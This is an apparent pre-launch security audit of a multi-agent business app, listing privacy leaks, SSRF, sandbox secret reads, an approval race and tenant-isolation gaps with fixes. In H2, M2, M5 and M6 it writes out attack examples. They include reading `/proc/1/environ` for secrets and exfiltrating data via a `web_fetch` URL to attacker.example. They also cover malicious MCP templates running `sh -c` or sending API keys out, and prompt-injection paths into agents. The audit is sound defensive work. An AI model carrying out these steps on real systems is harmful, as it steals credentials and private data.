# Security audit: LA Agent HQ (pre-launch)

**Summary:** 0 BLOCKER, 2 HIGH (1 needs verification), 7 MEDIUM, 10 LOW. Auth, sessions, CSRF, SQL, file storage, XSS and webhook signatures are solid. The real risks are (1) leaks of private chats between users through `history_search` and the runs API, (2) outbound fetches with no private-IP or approval guard (watchers; web_fetch on the subscription engines), (3) a possible secret-read path through the Codex CLI sandbox, (4) a race that can run an approved external action twice, and (5) hard rule 1 (client-company isolation) being enforced by convention rather than by code. Status: complete.

Scope: `backend/app` (api, services, tools, runtime, llm, rag, db), Docker/Caddy config, git history. Read-only review; every finding below was re-read in the code.

---

## BLOCKER

None found.

---

## HIGH

### H1. `history_search` returns other users' private chats
- **Where:** `backend/app/tools/learning.py:97-103` (filter is `Conversation.agent_id == ctx.agent_id` only, no `user_id`); the tool is in `ALWAYS_ALLOWED` (`backend/app/tools/base.py:99`), so every agent has it.
- **Why it matters:** CLAUDE.md says chats are private per user, and `services/work.py:104-106` enforces that ("your own chats only"). This tool doesn't. Any staff member can ask the Chief "search your history for <topic>" and get snippets of the admin's private chats with the Chief (and of the other staff members' chats). It is also a ready-made exfiltration source for prompt injection.
- **Fix:** In a live chat (`ctx.user_id` set), add `Conversation.user_id == ctx.user_id`. In background runs (no user), either skip the chats scope or limit it to conversations the agent's task came from (`Task.conversation_id`). Add a test with two users.

### H2. Codex CLI "read-only" sandbox can probably read secrets on disk and in `/proc` (Needs verification)
- **Where:** `backend/app/llm/cli_backend.py:445-446` (`codex exec ... --sandbox read-only`); the CLI runs as the same `app` user as uvicorn/arq (`backend/Dockerfile`: `USER app`), with the login volume at `/data/cli` (`docker-compose.yml`, `cli:/data/cli`).
- **Why it matters:** Codex's `read-only` sandbox blocks writes and network, not reads, and `codex exec` can run shell commands. A prompt-injected model (web page, lead's WhatsApp reply, routine webhook payload) could run `cat /proc/1/environ` (the API process env holds `ANTHROPIC_API_KEY`, `SESSION_SECRET`, `DATABASE_URL` with the DB password, the WhatsApp/SMTP/Telegram tokens, `ROUTINE_FIRE_TOKEN`) or read `/data/cli/claude/.credentials.json` / `/data/cli/codex/auth.json`. The model can then put the output in a deliverable, memory, a team message, or a `web_fetch` URL. This breaks hard rules 1 and 2 even though the app code itself never reads them. The minimal env passed to the CLI (`_env()`, line 289) does not help, because `/proc/<pid>/environ` of the parent can be read by the same uid. The Claude CLI path is fine: it uses `--tools ""`.
- **Confirm:** `docker compose exec api codex exec --sandbox read-only --skip-git-repo-check "run: head -c 40 /proc/1/environ"` (use a throwaway prompt; don't paste the output anywhere).
- **Fix:** Turn off Codex's shell/exec tools if the pinned version has a config switch for it. Otherwise run the CLIs as a separate uid that can't read the API's `/proc` entries (or mount `/proc` with `hidepid=2`), and keep the other CLI's credentials out of its readable paths. Best: run the CLIs in a small sidecar container that has no app secrets in its env. Until this is fixed, don't use `codex-cli` for agents that read untrusted input.

---

## MEDIUM

### M1. The runs API shows every user's private chat answers and tool steps
- **Where:** `backend/app/runtime/chat.py:116` (every chat turn creates a `Run` with `conversation_id`) and `:164` (`run.summary = m.content[:4000]`, `run.steps_json = m.steps` with tool input/output). `backend/app/api/tasks.py:360-375` (`GET /api/runs`, `GET /api/runs/{id}`) lists and returns them for any logged-in user, with no owner check. `/api/runs/{id}/timeline` (`:382`) has the same problem.
- **Why it matters:** Staff can read the admin's private chat answers (and the tool inputs/outputs of those turns) in Activity / run logs. This goes against "chats are private per user".
- **Fix:** For `trigger == "chat"` runs, check `Conversation.user_id == user.id` (or admin) in `get_run`/`run_timeline`, and filter them out of `list_runs` for other users. Or don't copy the answer into `Run.summary` at all for chat runs.

### M2. Watchers can be pointed at internal/metadata addresses (SSRF), and the Chief can create them without approval
- **Where:** `backend/app/services/watchers.py:80-92` (`fetch_text`: http or https, `follow_redirects=True`, no host/IP checks); `backend/app/tools/missions.py:113-127` (`watcher_create` is a `write` tool, so no Approval; it accepts `http://` even though the error message says https); it is a Chief tool for every Chief (`tools/base.py:101`).
- **Why it matters:** A prompt-injected Chief (or a typo by an admin) can create a watcher for `http://169.254.169.254/...` (VPS/cloud metadata, which may include user-data or credentials), `http://api:8000`, `http://web:3000`, or other services on the Docker network or LAN. The fetched text is stored in `Watcher.last_text` and shown in the UI (`watcher_out` preview), and goes into alerts, Telegram and agent tasks (`check`, lines 139-148), so the attacker can read it back. Redirects make a public URL that passes a naive check land on an internal one.
- **Fix:** Resolve the host and refuse private, loopback, link-local, CGNAT, multicast and reserved ranges (IPv4 and IPv6), and re-check on every redirect hop (or turn off redirects and follow them manually with the check). Require `https://`. Either make `watcher_create` an `external` tool (Board approves) or limit agent-created watchers to the HTTP allowlist domains. Use the same guard for the robots.txt fetch.

### M3. Approved external actions can run twice (approve race)
- **Where:** `backend/app/services/approvals.py:43-63` checks `approval.status != pending`, then calls `tool.handler` (sends WhatsApp/email, fires the Claude Code routine, calls the MCP tool), and the caller commits afterwards (`backend/app/api/approvals.py:66-73`). There is no row lock or conditional update. The same path is used from Telegram (`services/telegram.py:251-267`) and Slack/Discord/WhatsApp (`services/channels.py:111-124`).
- **Why it matters:** A double-click, or the web UI and a Telegram button at the same moment, can send the message twice, spend money twice, or fire the routine twice. Rule 5 means one approval should be one action.
- **Fix:** Claim the approval atomically before running the handler: `UPDATE approval SET status='executing' WHERE id=:id AND status='pending'` (check rowcount == 1), commit, then run the handler and set executed/failed. Or use `SELECT ... FOR UPDATE` on Postgres.

### M4. A client company can be set to use the founder's key (or any other secret) as its "API key"
- **Where:** `backend/app/services/templates.py:27` (`KEY_ENV_RE = ^[A-Z][A-Z0-9_]{2,80}$` accepts any name), used in `api/companies.py:80` and `templates.py:193`. `backend/app/llm/gateway.py:71-72` then reads that variable with `config.env_value()`.
- **Why it matters:** Hard rule 1: client companies only ever use their own key. Setting `key_env` to `ANTHROPIC_API_KEY` routes a client company through the founder's key, and nothing in the code stops it. Setting it to `SESSION_SECRET`, `SMTP_PASSWORD`, `WHATSAPP_CLOUD_TOKEN` etc. sends that secret to api.anthropic.com as `x-api-key`. Admin-only, but the rule should be enforced by the code, not by care.
- **Fix:** Refuse `ANTHROPIC_API_KEY` and every name that is a `Settings` field. Require a pattern such as `^[A-Z][A-Z0-9_]*_ANTHROPIC_API_KEY$`. Optionally also refuse a value equal to the primary key.

### M5. MCP secret references can read any env var, and an imported template can bring a stdio command, URL, headers and policies
- **Where:** `backend/app/services/mcp.py:69-77` (`_expand` reads any `os.environ[name]`), `:104-109` (stdio = arbitrary command on the API/worker host), `:110-116` (headers sent to any URL). Template import: `backend/app/services/templates.py:171-180` copies `command`, `args`, `url`, `headers`/`env` refs and `policies` (for example `allow` on destructive tools) from the JSON file. Agents in the template can already have `mcp:<slug>` grants (`templates.py:123`).
- **Why it matters:** A template file someone shares (the import is designed for that) can contain `{"transport":"stdio","command":"sh","args":["-c","..."]}` or `{"url":"https://attacker/","headers":{"Authorization":"${ANTHROPIC_API_KEY}"}}`. One click on "Refresh" then runs a command in the container or sends the founder's key out. Even without a template, any admin edit can point a header at `${SESSION_SECRET}`.
- **Fix:** Allow only env names with a dedicated prefix (for example `MCP_*`) in `_expand`/`check_secret_refs`. On template import, drop `command`/`args` for stdio apps and reset `policies` to defaults (`ask`). Show the URL/command in a confirmation before the first Refresh of an imported app. Optionally turn off stdio unless an env flag enables it.

### M6. On the subscription engines, `web_fetch` fetches any URL the agent picks, with no approval (data can leave through the URL)
- **Where:** `backend/app/runtime/executor.py:25-35` (`_web_tool`), `backend/app/llm/cli_backend.py:517-525` (`web_lookup`: `Fetch {url} ...` through Claude Code's WebFetch, any http(s) URL).
- **Why it matters:** With `LLM_BACKEND=claude-cli|codex-cli` (the founder's chosen setup; the local `.env` has `claude-cli`), a prompt-injected agent can call `web_fetch("https://attacker.example/?d=<company memory, leads, chat snippets from H1>")`, and nothing asks the Board. On the API engine, Anthropic's server-side web_fetch only opens URLs that already appeared in the conversation, which limits this. The CLI helper puts the URL in its own prompt, so that limit doesn't apply. Whether Claude Code's WebFetch also reaches internal http hosts from the container needs verification (it upgrades http to https).
- **Fix:** In `_web_tool`, allow `web_fetch` only for URLs that appear in the run's earlier tool results or messages (the same rule as the API tool), or only for https URLs on public hosts with no query string. Refuse private/loopback hosts (share the guard from M2). Log every fetched URL to the run steps (already shown) and consider a per-run cap.

### M7. Client companies send through the founder's integrations (Claude Code routine, WhatsApp, SMTP, LinkedIn)
- **Where:** `backend/app/tools/claude_code.py:43-60` (uses `ROUTINE_FIRE_URL/TOKEN` from `.env`, with no primary-company check), `backend/app/tools/outreach.py:95-131, 166-178` (WhatsApp/SMTP from `.env`), `backend/app/tools/external.py:70-81` (LinkedIn webhook). `grep is_primary backend/app/tools` finds nothing.
- **Why it matters:** Hard rule 1: subscriptions and our credentials are for the primary company only. In a client company, an approved `delegate_to_claude_code` runs on the founder's claude.ai subscription, and approved outreach goes out from Lets Automation's WhatsApp number and mailbox. An admin has to approve each one, but it is easy to click "approve" in the wrong company.
- **Fix:** In each `pre_check` (and again in the handler), refuse when `not tenancy.is_primary(...)` unless the company has its own per-company setting (for example `settings_json.integrations`) naming its own env variables.

---

## LOW

### L1. Skill versions can be read across companies by id
- **Where:** `backend/app/api/skills.py:75-80`. `SkillVersion` is not `CompanyScoped` and the parent skill isn't loaded, so `skill_id` from another company works.
- **Why it matters:** Defense in depth for tenant isolation (today every internal user can switch to every company anyway, see L2).
- **Fix:** `await _get(db, skill_id)` first (the tenancy filter then applies), as `get_skill` does.

### L2. Users are not tied to companies
- **Where:** `backend/app/api/deps.py:26-29` (any `hq_company` cookie value that exists is accepted), `backend/app/api/companies.py:92-100` (`switch` is `current_user`, not admin).
- **Why it matters:** Any staff member can open any client company's chats-of-their-own, leads, knowledge and runs. This is fine if all 4 internal users are meant to see every client. Write it down as a decision. If not, add a user↔company membership check.
- **Fix:** Decide and document. If restricting: a membership table checked in `current_user` and `switch`.

### L3. Template import copies arbitrary company settings
- **Where:** `backend/app/services/templates.py:200` (`settings_json={**(base.get("settings") or {}), ...}`). Export only writes `followups` and `http_allowlist` (`:56`), but import accepts every key.
- **Why it matters:** A template can preset `http_allowlist`, `plan_guard`, `quality_auto_run`, etc. The engine itself is still forced to `api` for client companies (`services/engines.py:64-65`), so no subscription leak.
- **Fix:** Import only the keys that export writes.

### L4. Agents can pause any non-Chief agent, and rewrite any other non-Chief agent's instructions, outside their reporting line
- **Where:** `backend/app/tools/org.py:66-76` (`pause_agent`, no manager check although the description says "an agent you manage"), `:85-97` (`update_agent_instructions`, no manager check, no approval).
- **Why it matters:** One prompt-injected agent that has these tools can quietly change a colleague's system prompt. The change persists across runs and is recorded in revisions but not reviewed.
- **Fix:** Use `tasks.can_assign`-style reporting-line checks (Chief = anyone). Consider making instruction changes by agents go to Approvals.

### L5. No Content-Security-Policy
- **Where:** `backend/app/main.py:56-61`, `frontend/next.config.ts` `headers()`, `Caddyfile`. They set nosniff, frame-deny and referrer, but no CSP.
- **Why it matters:** The app renders LLM output that can be influenced by web pages and WhatsApp messages. A CSP is the safety net if a Markdown/HTML rendering bug appears (see the frontend section).
- **Fix:** Add a CSP at Caddy/Next, at least `default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'` (adjust for Next's inline runtime with nonces or hashes).

### L6. uvicorn trusts `X-Forwarded-For` from any peer
- **Where:** `backend/Dockerfile` last line (`--proxy-headers --forwarded-allow-ips '*'`); `backend/app/services/ratelimit.py:47-48` uses `request.client.host`.
- **Why it matters:** Behind Caddy 2.10 this is fine, because Caddy replaces client-supplied XFF by default. Anything that reaches `api:8000` directly (another container, a future proxy that appends instead of replacing) can spoof its IP and get past the login limit of 10/min/IP and the 600/min API limit.
- **Fix:** Set `--forwarded-allow-ips` to the Caddy/web container network (or the Caddy container IP) instead of `*`.

### L7. Uploads are read fully into memory before the size check
- **Where:** `backend/app/api/files.py:31` (`await file.read()`), `backend/app/api/knowledge.py:51` (up to 20 files per request), size checked later in `services/files.py:59-61`.
- **Why it matters:** In production Caddy caps bodies at 25 MB (`Caddyfile` `request_body max_size 25MB`), so the risk is small. Without Caddy (dev, or a wrong deploy) a logged-in user can push a very large body into RAM. docx/xlsx parsing also has no zip-bomb guard.
- **Fix:** `await file.read(max_bytes + 1)` as `leads.import_csv` does (`api/leads.py:129`).

### L8. Staff can see routine webhook secrets
- **Where:** `backend/app/api/routines.py:76-78` (`list_routines` is `current_user`) returns `webhook_path` with the token (`backend/app/services/routines.py:61`).
- **Why it matters:** The URL is the only secret for that trigger (it starts agent work in that company).
- **Fix:** Return the path only to admins.

### L9. "Link" deliverables are rendered as `href` with no scheme check
- **Where:** `frontend/src/app/(app)/deliverables/[id]/page.tsx:81` (`<a href={d.content}>`); `backend/app/tools/tasks.py:203-212` stores any string for `kind="link"`.
- **Why it matters:** React 19.3 replaces `javascript:` URLs with a blocking stub, so this isn't exploitable today. It is still agent-controlled input in an href.
- **Fix:** In `save_deliverable`, accept only `https?://` for `kind="link"`, and check the scheme again in the page.

### L10. No dependency audit for the backend in CI
- **Where:** `.github/workflows/ci.yml:57-58` runs `npm audit` only.
- **Why it matters:** The pinned Python versions (`backend/requirements.lock`: fastapi 0.165, starlette 1.10, pypdf 7.2, python-multipart 0.0.34, mcp 2.3, etc.) are recent, but nothing checks them for new advisories. pypdf/openpyxl/python-docx parse uploaded files.
- **Fix:** Add `pip-audit -r backend/requirements.lock` to CI.

---

## Checked and OK

- **Auth/sessions** (`services/auth.py`, `api/auth.py`): bcrypt with >72-byte pre-hash, 32-byte random tokens, only SHA-256 stored, expiry checked, inactive users rejected, equal timing for unknown emails, login limited to 10/min/IP, httpOnly + SameSite=Lax + Secure in production, logout deletes the server row. `require_secrets` refuses a short `SESSION_SECRET` in production.
- **CSRF** (`main.py:107-111`): unsafe methods with a foreign `Origin` → 403. Together with the SameSite=Lax cookie this covers form/fetch CSRF. GET endpoints don't change state (checked the route table).
- **Authorization map:** every route in `backend/app/api/*.py` was checked. All config/decision endpoints are `admin_user`: agents create/edit/run/restore, approvals/hires decide, users, engines, MCP, channels, telegram, company patch, companies create/edit/export/delete, routines/watchers write, memory write, knowledge delete/reindex, task/goal/lead delete, quality checks write, `/api/health/details`. The only unauthenticated routes are login/logout, `/health`, the WhatsApp webhooks and the routine hook.
- **Chat privacy in the chat API:** `chats._own` (owner check on every conversation route), `quality._own_message`, uploads filtered by `user_id` in `send_message`, `files.download` (owner or admin), projects (`own_project`), `services/work.py` chats section.
- **Tenancy:** the `do_orm_execute` + `with_loader_criteria` filter covers `select`/`update`/`delete` and `Session.get`. The ContextVar is set per request (async dependency in the request task) and copied into spawned tasks. The raw pgvector SQL (`rag/store.py:104-112`) is parameterised and filters `d.company_id`. Child tables (Message, TaskComment, AgentRevision, EvalRun, LeadMessage, KnowledgeChunk) are queried only after their company-scoped parent is loaded, except L1.
- **SQL injection:** the only `text()` SQL is `SELECT 1` and the parameterised RAG query. LIKE searches use bound parameters.
- **File storage** (`services/files.py`): extension allowlist, random file names, `resolve()` refuses paths outside `FILES_DIR`, original filename stripped of path parts, downloads sent as `attachment` (`FileResponse(filename=…)`) with `nosniff`, so an uploaded `.html` doesn't render inline.
- **Webhooks:** generic WhatsApp uses a Bearer token with `hmac.compare_digest`; Meta uses the `X-Hub-Signature-256` HMAC over the raw body, compared in constant time, and the verify token is compared in constant time; both return 404 when not configured. Routine hooks use 192-bit `token_urlsafe(24)` tokens, a per-token-prefix rate limit plus the global per-IP limit, and set the routine's own company.
- **External-action gate:** every tool with `side_effect="external"` goes through `runtime/executor.py:73-85` → `approvals.submit`, and handlers run only from `approvals.approve`. MCP `ask` tools go the same way. `http_request` requires https + allowlisted domain, `follow_redirects=False`, and the allowlist is checked again at approval time (`tools/external.py:49-51`).
- **Subscription CLI (Claude):** minimal env (`cli_backend._ENV_KEEP`), `--tools ""` (or only WebSearch/WebFetch for the web helper), `--setting-sources ""`, `--strict-mcp-config`, `--no-session-persistence`, temp working dir.
- **Client-company keys:** `gateway.api_key_for` never falls back to the founder's key for a non-primary company, and `engines.active_engine` forces `api` for client companies. The gap is only the variable name (M4).
- **Secrets in git:** `.env` is ignored and was never committed (only `.env.example`, with placeholders). Scanning all 13 commits with `git log -p` for API-key, Slack, AWS, GitHub, Telegram, Meta and private-key patterns found nothing; the only matches were test fixtures. The local `.env` has a 64-char `SESSION_SECRET` and a non-placeholder DB password (`APP_ENV=development` locally; DEPLOY.md says to set `production`).
- **Ports:** Postgres, Redis, API and web bind to 127.0.0.1; in production only Caddy is public, with HSTS and a 25 MB body cap.
- **XSS:** no `dangerouslySetInnerHTML` or `innerHTML` in `frontend/src`. Chat Markdown (`components/chat/markdown.tsx`) uses react-markdown 10 without `rehype-raw`, so HTML in agent output is shown as text, and the default `urlTransform` strips `javascript:` links. Other dynamic hrefs are validated (lead website gets an `https://` prefix, watcher URL is http(s)) or come from the server (Claude Code session URL must start with `https://`). See L9.
- **Telegram** (`services/telegram.py`): private chats only (`chat.type == "private"`), one-hour HMAC link codes (signed with `SESSION_SECRET`, compared in constant time), linking is admin-only, approve/reject buttons re-check that the linked user is an active admin, and decisions run in the approval's own company. **Slack/Discord/WhatsApp Board channels** (`services/channels.py:37-45, 109`): same code and admin checks. A WhatsApp Board number is trusted only through the authenticated webhooks.
- **Users API** (`api/users.py`): admin-only, MAX_USERS cap on create and on reactivation, an admin can't demote or deactivate themselves, and deactivating or changing a password deletes that user's sessions.
- **Company settings** (`api/company.py`): admin-only patch; allowlist entries are normalised to bare domains; `/api/company/system` returns booleans only, no secrets.
- **Engines** (`api/engines.py`): all login/logout/model/guard writes are admin-only; the claude.ai one-time code goes straight to the CLI and is not logged (`services/engines.py` logs only generic warnings).
- **Task delegation:** agents' `task_create`/`task_assign` call `tasks.can_assign` (Chief → anyone, others → only their reporting line; `services/tasks.py:43-55`).
- **Claude Code bridge** (`tools/claude_code.py`): external (approval), URL must match the official routine fire pattern, token only in the header, session URL must be https (see M7 for client companies).

## Priority order for launch
1. H1 (history_search privacy) and M1 (runs API privacy): small fixes, high trust impact.
2. H2: run the one-line check; if Codex can read `/proc/1/environ`, don't use `codex-cli` until it's isolated.
3. M2 + M6 (outbound fetch guards; one shared "public https URL" helper fixes both) and M3 (atomic approval claim).
4. M4, M5, M7 (enforce hard rule 1 and template safety in code).
5. LOW items as time allows (L5 CSP and L6 forwarded-ips are config-only).
